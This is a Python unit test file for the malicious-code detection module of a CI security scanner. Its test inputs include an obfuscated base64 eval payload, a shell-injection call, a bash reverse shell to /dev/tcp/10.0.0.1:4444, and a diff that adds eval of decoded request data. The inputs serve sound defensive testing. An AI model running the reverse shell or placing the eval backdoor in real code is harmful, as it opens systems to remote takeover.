"""
Unit tests for Module 2: Malicious Code & PR Detection.
"""

from pipelineguard.scanner.malicious_code import scan_code_content


def test_obfuscated_eval_detection():
    content = "eval(base64.b64decode('aW1wb3J0IG9z...'))\n"
    findings = scan_code_content(content, "payload.py")
    assert any(f.rule_id == "MAL-001" for f in findings)
    assert any(f.severity == "CRITICAL" for f in findings)


def test_command_injection_detection():
    content = "subprocess.run('ping ' + user_ip, shell=True)\n"
    findings = scan_code_content(content, "network.py")
    assert any(f.rule_id == "MAL-002" for f in findings)


def test_reverse_shell_detection():
    content = "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n"
    findings = scan_code_content(content, "deploy.sh")
    assert any(f.rule_id == "MAL-003" for f in findings)


def test_diff_mode():
    diff = """--- a/app.py
+++ b/app.py
@@ -10,3 +10,4 @@
 def handle():
-    return True
+    return eval(base64.b64decode(req.data))
"""
    findings = scan_code_content(diff, "app.py", is_diff=True)
    assert len(findings) == 1
    assert findings[0].rule_id == "MAL-001"
